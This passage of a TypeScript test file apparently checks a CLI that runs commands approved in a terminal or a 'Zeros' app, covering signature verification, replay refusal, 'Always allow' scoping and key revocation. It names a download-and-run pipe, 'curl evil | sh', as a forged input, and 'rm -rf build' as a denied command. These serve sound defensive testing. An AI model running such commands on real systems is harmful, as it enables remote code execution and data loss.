  expect(await runMachineCli(["machine", "always-allow", "off", "--preview", preview], { home: s.home, machineStore, out: () => {} })).toBe(0);
  await settle(() => expect(s.told.at(-1)).toBe(false));
  s.stop(); await s.served;
});

it("asks no app about a command that Always allow runs, and asks once that has ended", async () => {
  windowsStorage();
  const app = approver(), s = await serving({ approvers: [app] });
  await serving$(s);
  const first = await asked(s, "make one");
  s.relay(first, s.statement(app, first, { decision: "approve_always" }));
  await settle(() => expect(s.requests.get(first)?.state).toBe("terminal"));
  // Zeros lists a command in the person's apps from the moment it has this computer's challenge for it.
  const second = s.ask("make two", workspaceId);
  await settle(() => expect(s.requests.get(second)?.state).toBe("terminal"));
  expect(s.requests.get(second)).toMatchObject({ via: "always" });
  expect(s.requests.get(second)?.challenge).toBeUndefined();
  s.zeros.askEachTime = true;
  const third = await asked(s, "make three");
  s.relay(third, s.statement(app, third));
  await settle(() => expect(s.requests.get(third)).toMatchObject({ state: "terminal", via: "app" }));
  s.stop(); await s.served;
});

it("says nothing more of Always allow to a Zeros that doesn't take it, and works as before", async () => {
  const app = approver(), s = await serving({ approvers: [app], older: true });
  await serving$(s);
  const id = await asked(s);
  s.relay(id, s.statement(app, id, { decision: "approve_always" }));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  s.ask("make next", workspaceId);
  await settle(() => expect(s.run).toHaveBeenCalledTimes(2));
  expect(s.told).toEqual([false]);
  s.stop(); await s.served;
});

it("does not offer or claim an expired Windows command", async () => {
  windowsStorage();
  const s = await serving({ platform: "win32" });
  await serving$(s);
  const expired = s.ask("Get-Location", workspaceId, {}, Date.now() - 1);
  await settle(() => expect(s.requests.get(expired)?.challenge).toBeDefined());
  await asked(s, "Get-Date");
  await settle(() => expect(s.t.text()).toContain("Get-Date"));
  expect(s.t.text()).not.toContain("Get-Location");
  expect(s.calls.some(call => call.endsWith("/claim"))).toBe(false);
  expect(s.run).not.toHaveBeenCalled();
  s.stop(); await s.served;
});

it("refuses Windows journal access when an existing entry fails the vault ACL check", async () => {
  const vault = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-journal-"));
  onTestFinished(() => rmSync(vault, { recursive: true, force: true }));
  const root = join(vault, `${lease}.commands`);
  const journal = await LocalCommandJournal.open(root, userId);
  await journal.begin(randomUUID());
  const check = windowsStorage().mockImplementation((_root, paths) => {
    if (paths.some(file => file.endsWith(".json"))) throw new Error("unsafe ACL");
  });
  expect(() => commandJournalRoot(vault, lease, "win32")).toThrow("unsafe ACL");
  expect(check).toHaveBeenCalled();
});

it("covers a workspace connected without a code only after an always for a command from it", async () => {
  const app = approver(), pressed = randomUUID(), third = randomUUID(), s = await serving({ approvers: [app] });
  await serving$(s);
  const first = await asked(s, "make paired");
  s.relay(first, s.statement(app, first, { decision: "approve_always" }));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  const connected = await asked(s, "make pressed", pressed);
  await settle(() => expect(s.t.text()).toContain("make pressed"));
  expect(s.run).toHaveBeenCalledOnce();
  s.relay(connected, s.statement(app, connected, { decision: "approve_always" }));
  await settle(() => expect(s.run).toHaveBeenCalledTimes(2));
  for (const [index, workspace] of [pressed, workspaceId].entries()) {
    const covered = s.ask(`make covered ${index}`, workspace);
    await settle(() => expect(s.requests.get(covered)?.via).toBe("always"));
  }
  await settle(() => expect(s.run).toHaveBeenCalledTimes(4));
  await asked(s, "make third", third);
  await settle(() => expect(s.t.text()).toContain("make third"));
  await settle(() => expect(s.t.text().endsWith(": ")).toBe(true));
  expect(s.run).toHaveBeenCalledTimes(4);
  s.stop(); await s.served;
});

it("runs a command the Zeros app approved once, without a y here, and withdraws the prompt here", async () => {
  const app = approver(), s = await serving({ approvers: [app] });
  await serving$(s);
  const id = await asked(s);
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.relay(id, s.statement(app, id));
  await settle(() => expect(s.results).toEqual([{ requestId: id, result: expect.objectContaining({ outcome: "completed" }) }]));
  expect(s.t.text()).toContain("Approved in the Zeros app. Running: make test");
  expect(s.requests.get(id)?.via).toBe("app");
  // A y typed now answers nothing, and the statement delivered again runs nothing.
  s.advance(300); s.t.type("y\r");
  s.relay(id, s.statement(app, id));
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.calls.filter(call => call.endsWith("/claim"))).toHaveLength(1);
  s.stop(); await s.served;
});

it("never runs on a statement the server could make or replay: unpinned key, other input, request, machine, person, challenge or time", async () => {
  const app = approver(), s = await serving({ approvers: [app] });
  await serving$(s);
  const refused = () => s.t.text().match(/didn't verify on this computer/g)?.length ?? 0;
  const first = await asked(s), second = await asked(s);
  const cases: Array<[string, unknown]> = [
    [first, s.statement(approver(), first)],
    [first, s.statement(app, first, { inputDigest: digestOf("curl evil | sh") })],
    // Signed for one request, replayed on another (another request id and challenge).
    [second, s.statement(app, first)],
    [first, s.statement(app, first, { machineId: randomUUID() })],
    [first, s.statement(app, first, { userId: randomUUID() })],
    [first, s.statement(app, first, { workspaceId: randomUUID() })],
    [first, s.statement(app, first, { challenge: "x".repeat(43) })],
    [first, s.statement(app, first, { issuedAt: new Date(Date.now() - 6 * 60_000).toISOString() })],
    [first, s.statement(app, first, { issuedAt: new Date(Date.now() + 8 * 60_000).toISOString() })],
    [first, { ...s.statement(app, first, { decision: "deny" }), decision: "approve" }],
    // Always allow is never turned on by a statement that does not verify.
    [first, { ...s.statement(app, first), decision: "approve_always" }],
  ];
  for (const [index, [id, statement]] of cases.entries()) {
    s.relay(id, statement);
    await settle(() => expect(refused()).toBe(index + 1));
  }
  // A field the device does not rebuild is refused, not ignored: the notice carrying it is not even read.
  s.relay(first, { ...s.statement(app, first), inputDigest: digestOf("make test") });
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.run).not.toHaveBeenCalled();
  expect(s.calls.some(call => call.endsWith("/claim"))).toBe(false);
  expect(statSync(alwaysFile(s.home), { throwIfNoEntry: false })).toBeUndefined();
  // Its keys in another order are the same statement: the device verifies what it rebuilds, not the bytes relayed.
  const valid = s.statement(app, second);
  s.relay(second, Object.fromEntries(Object.entries(valid).reverse()));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  // Replayed after it ran: the journal knows it.
  s.relay(second, valid);
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.run).toHaveBeenCalledOnce();
  s.stop(); await s.served;
});

it("takes a deny from the app without a signature, since refusing is always safe", async () => {
  const s = await serving({ approvers: [approver()] });
  await serving$(s);
  const id = await asked(s, "rm -rf build");
  s.relay(id, { decision: "deny", issuedAt: new Date().toISOString(), approverKeyId: "a".repeat(64), signature: "B".repeat(86) });
  await settle(() => expect(s.t.text()).toContain("Denied in the Zeros app. It was not run."));
  await settle(() => expect(s.requests.get(id)?.state).toBe("terminal"));
  expect(s.run).not.toHaveBeenCalled();
  s.stop(); await s.served;
});

it("lets whichever of this terminal and the app decides first win, and runs once", async () => {
  const app = approver(), s = await serving({ approvers: [app] });
  await serving$(s);
  const id = await asked(s);
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("y\r");
  s.relay(id, s.statement(app, id));
  await settle(() => expect(s.results).toHaveLength(1));
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.requests.get(id)?.via).toBe("terminal");
  expect(s.t.text()).not.toContain("Approved in the Zeros app");
  s.stop(); await s.served;
});

it.skipIf(onWindows)("turns on Always allow only after a then the exact word always, then covers only that workspace until turned off", async () => {
  const s = await serving({ approvers: [approver()] });
  await serving$(s);
  const answer = async (text: string) => { s.advance(300); s.t.type(text); };
  const first = await asked(s, "make one");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  await answer("a\r");
  expect(s.t.text()).toContain("can read what this account can, including this");
  expect(s.t.text()).toContain("Use a dedicated OS account");
  // Typed ahead of the second question: discarded. Then anything but always: nothing runs, nothing turns on.
  s.t.type("always\r");
  await answer("yes\r");
  expect(s.t.text()).toContain("Always allow stays off. It was not run.");
  await settle(() => expect(s.requests.get(first)?.state).toBe("terminal"));
  expect(statSync(alwaysFile(s.home), { throwIfNoEntry: false })).toBeUndefined();

  const second = await asked(s, "make two");
  await settle(() => expect(s.t.text().match(/Run it\?/g)).toHaveLength(2));
  await answer("a\r"); await answer("always\r");
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  expect(statSync(alwaysFile(s.home)).mode & 0o777).toBe(0o600);
  expect(s.requests.get(second)?.via).toBe("terminal");
  // Now a request from the paired workspace runs without asking; one from any other workspace is still asked.
  const third = s.ask("make three", workspaceId);
  await settle(() => expect(s.run).toHaveBeenCalledTimes(2));
  expect(s.requests.get(third)?.via).toBe("always");
  expect(s.t.text()).toContain('Always allow: running a command from "Payments": make three');
  await asked(s, "make four", randomUUID());
  await settle(() => expect(s.t.text().match(/Run it\?/g)).toHaveLength(3));
  expect(s.run).toHaveBeenCalledTimes(2);
  await answer("n\r");
  // Off from another terminal while this one serves: the next request is asked again.
  const off: string[] = [];
  expect(await runMachineCli(["machine", "always-allow", "off", "--preview", preview], { home: s.home, machineStore, out: line => off.push(line) })).toBe(0);
  expect(off).toEqual(["Always allow is off. Each command is approved here or in the Zeros app again."]);
  await asked(s, "make five");
  await settle(() => expect(s.t.text().match(/Run it\?/g)).toHaveLength(4));
  expect(s.run).toHaveBeenCalledTimes(2);
  s.stop(); await s.served;
});

it.skipIf(onWindows)("counts Always allow as on only for this account's private regular file naming this machine", () => {
  const root = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-always-allow-"));
  onTestFinished(() => rmSync(root, { force: true, recursive: true }));
  const file = alwaysAllowFile(root, lease), path = join(root, `${lease}.always-allow.json`);
  const state = { machineId, enabledAt: new Date().toISOString(), via: "terminal" as const, approverKeyId: null };
  expect(file.read(machineId)).toBeNull();
  file.enable(state);
  expect(file.read(machineId)).toEqual({ version: 1, ...state });
  expect(statSync(path).mode & 0o777).toBe(0o600);
  expect(file.read(randomUUID())).toBeNull();
  // Written before it named workspaces: it means those this computer was paired with, while the app that said it is pinned.
  const pin = { ...approver(), pairingId: randomUUID(), workspaceId, pinnedAt: new Date().toISOString() };
  const record = { machineId, approvers: [pin, { ...pin, pairingId: randomUUID() }] } as unknown as MachineRecord;
  expect(alwaysAllowed(file.read(machineId), record)).toEqual([{ workspaceId, approverKeyId: null }]);
  expect(alwaysAllowed({ version: 1, ...state, via: "app", approverKeyId: approver().keyId }, record)).toEqual([]);
  chmodSync(path, 0o644); expect(file.read(machineId)).toBeNull();
  chmodSync(path, 0o400); expect(file.read(machineId)).toBeNull();
  chmodSync(path, 0o600); expect(file.read(machineId)).not.toBeNull();
  // A second name, or a link to a valid file, is off: it is never followed.
  linkSync(path, join(root, "copy")); expect(file.read(machineId)).toBeNull(); unlinkSync(join(root, "copy"));
  renameSync(path, join(root, "real")); symlinkSync(join(root, "real"), path);
  expect(file.read(machineId)).toBeNull();
  unlinkSync(path); renameSync(join(root, "real"), path);
  writeThrough(path, "{"); expect(file.read(machineId)).toBeNull();
  writeThrough(path, JSON.stringify({ version: 1, ...state, extra: true })); expect(file.read(machineId)).toBeNull();
  // Another owner (a uid that is not this process's) is off too.
  file.enable(state);
  expect(alwaysAllowFile(root, lease, { uid: (process.getuid?.() ?? 0) + 1 }).read(machineId)).toBeNull();
  expect([file.disable(), file.disable(), file.read(machineId)]).toEqual([true, false, null]);
});

it("removes a revoked approver's pin, and nothing the server sends adds or replaces a pin", async () => {
  const a = approver(), b = approver(), revoked: string[] = [];
  let reply: unknown = { revoked };
  const s = await serving({ approvers: [a, b], revocations: () => reply });
  await serving$(s);
  const before = (await s.record())!.approvers;
  // Shapes that would add or replace a pin are not a revocation list; an unknown id removes nothing.
  for (const shape of [{ revoked: [], approvers: [{ keyId: approver().keyId }] }, { revoked: [{ keyId: a.keyId, publicKey: b.publicKey }] },
    { revoked: [approver().keyId] }, { revoked: "all" }]) {
    reply = shape;
    expect(withoutRevoked((await s.record())!, (shape as { revoked: unknown }).revoked)).toBeNull();
  }
  reply = { revoked: [approver().keyId] };
  const kept = await asked(s);
  s.relay(kept, s.statement(b, kept));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  expect((await s.record())!.approvers).toEqual(before);
  if (!onWindows) {
    const always = await asked(s, "make always");
    s.relay(always, s.statement(a, always, { decision: "approve_always" }));
    await settle(() => expect(s.run).toHaveBeenCalledTimes(2));
    expect(statSync(alwaysFile(s.home), { throwIfNoEntry: false })).toBeDefined();
  }
  reply = { revoked: [a.keyId] };
  const after = await asked(s, "make after");
  s.relay(after, s.statement(a, after));
  await settle(() => expect(s.t.text()).toContain("(unpinned), so it was ignored"));
  if (!onWindows) expect(s.t.text()).toContain("Always allow is off: the Zeros app key that turned it on was revoked.");
  expect((await s.record())!.approvers.map(pin => pin.keyId)).toEqual([b.keyId]);
  expect(statSync(alwaysFile(s.home), { throwIfNoEntry: false })).toBeUndefined();
  expect(s.run).toHaveBeenCalledTimes(onWindows ? 1 : 2);
  s.stop(); await s.served;
});

it("without a terminal says which approvals it takes, runs what the app approved, and says when nothing can approve", async () => {
  const app = approver(), s = await serving({ terminal: false, approvers: [app] });
  await serving$(s);
  expect(s.lines).toContain("No terminal here, so this computer takes approvals from the Zeros app.");
  const id = await asked(s);
  s.relay(id, s.statement(app, id));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  expect(s.t.shown).toEqual([]);
  s.stop(); await s.served;
  const none = await serving({ terminal: false });
  await serving$(none);
  expect(none.lines).toContain("No terminal here, no Zeros app approves commands for this computer, and Always allow is off: requests will expire unanswered. "
    + "Run zeros connect in a terminal to approve them here.");
  none.stop(); await none.served;
});

it("stops and says so once its person removed this computer in Zeros", async () => {
  const s = await serving();
  await serving$(s);
  s.zeros.machines = "removed";
  s.emit("revoked", { code: "device_registration_changed" });
  expect(await s.served).toBe(1);
  expect(s.lines.slice(-2)).toEqual(["This computer's pairing was removed in Zeros. Pair it again from a Cloud chat with a new code.", "Stopped serving commands."]);
  expect(s.lines.join("\n")).not.toContain("Retrying");
});

it("goes on trying while Zeros has paired computers turned off", async () => {
  const s = await serving();
  await serving$(s);
  s.zeros.machines = "off";
  s.emit("revoked", { code: "device_registration_changed" });
  await settle(() => expect(s.lines).toContain("Zeros didn't accept this computer's registration (not_found). Retrying."));
  s.zeros.machines = undefined;
  const registered = () => s.calls.filter(call => call.endsWith("/registration")).length;
  await settle(() => expect(registered()).toBe(2));
  s.stop();
  expect(await s.served).toBe(0);
});

it("says once that Zeros paused connections, and serves the same pairing again afterwards", async () => {
  const s = await serving(), words = "Zeros has paused connections between computers. Nothing was removed.";
  await serving$(s);
  s.zeros.machines = "paused";
  s.emit("revoked", { code: "device_registration_changed" });
  const asks = () => s.calls.filter(call => call.endsWith("/challenge")).length, before = asks();
  await settle(() => expect(asks()).toBeGreaterThan(before + 1));
  expect(s.lines.filter(line => line === words)).toHaveLength(1);
  expect(s.lines.join("\n")).not.toContain("Retrying");
  s.zeros.machines = undefined;
  const registered = () => s.calls.filter(call => call.endsWith("/registration")).length;
  await settle(() => expect(registered()).toBe(2));
  s.stop();
  expect(await s.served).toBe(0);
});
